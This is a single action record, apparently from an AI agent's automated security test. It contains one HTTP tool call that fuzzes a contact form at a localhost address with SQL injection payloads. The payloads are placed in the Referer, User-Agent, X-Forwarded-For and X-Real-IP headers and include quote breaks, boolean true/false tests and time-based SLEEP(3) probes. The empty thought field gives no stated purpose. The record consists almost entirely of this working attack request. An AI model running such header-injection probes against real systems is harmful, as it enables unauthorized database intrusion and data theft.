# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"content-type":"application/x-www-form-urlencoded","form":{"email":"e@t.com","fullname":"a","phone":"1","subject":"s"},"fuzztag":true,"headers":{"Cookie":"PHPSESSID=abc123","Referer":"{{params(ref)}}","User-Agent":"{{params(ua)}}","X-Forwarded-For":"{{params(xff)}}","X-Real-IP":"{{params(xrip)}}"},"max-body-size":60,"max-requests":14,"method":"POST","redirect-times":0,"timeout":25,"url":"http://127.0.0.1:33084/send.php","variables":{"ref":["http://x/","http://x/'","http://x/' AND SLEEP(3)-- -"],"ua":["basic","basic'","basic' AND '1'='1","basic' AND '1'='2","basic' AND SLEEP(3)-- -"],"xff":["1.2.3.4","1.2.3.4'","1.2.3.4' AND SLEEP(3)-- -"],"xrip":["1.2.3.4'","1.2.3.4' AND SLEEP(3)-- -"]}},"identifier":"probe_header_injection"}
```

